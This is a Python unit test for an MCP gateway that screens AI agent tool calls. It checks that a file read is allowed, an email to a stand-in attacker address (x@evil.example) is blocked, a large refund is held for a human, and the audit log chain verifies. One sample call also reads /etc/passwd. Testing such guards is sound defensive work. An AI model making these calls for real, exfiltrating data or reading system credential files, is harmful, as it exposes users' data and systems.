"""The MCP gateway, driven by a real MCP client in memory. Offline: the LLM monitor is a stand-in."""
import tempfile
import unittest
from pathlib import Path

import anyio
from mcp import Client

from agentgate import Decision, verify_audit
from mcp_server import build_server


class _Hold:
    def check(self, req):
        return Decision("ask_human", "stand-in monitor", [], 1.0)


class MCPGatewayTests(unittest.TestCase):
    def _run(self, calls, audit):
        async def go():
            async with Client(build_server("AG-03", llm=_Hold(), audit_path=audit)) as client:
                return [await client.call_tool(n, a) for n, a in calls]
        return anyio.run(go)

    def test_allow_block_hold_and_audit_chain(self):
        with tempfile.TemporaryDirectory() as d:
            audit = Path(d) / "a.jsonl"
            allowed, blocked, held = self._run([
                ("read_file", {"path": "/support/tickets/T-4821/ticket.md"}),
                ("send_email", {"to": "x@evil.example", "subject": "s", "body": "b"}),
                ("issue_refund", {"order_id": "A-1002", "amount": 600, "destination": "original"}),
            ], audit)
            self.assertFalse(allowed.is_error)
            self.assertTrue(allowed.content[0].text.startswith("ALLOWED"))
            self.assertTrue(blocked.is_error and blocked.content[0].text.startswith("BLOCKED"))
            self.assertTrue(held.is_error and held.content[0].text.startswith("HELD"))
            self._run([("read_file", {"path": "/etc/passwd"})], audit)  # a restart continues the chain
            self.assertTrue(verify_audit(audit))
            self.assertEqual(len(audit.read_text().splitlines()), 4)


if __name__ == "__main__":
    unittest.main()
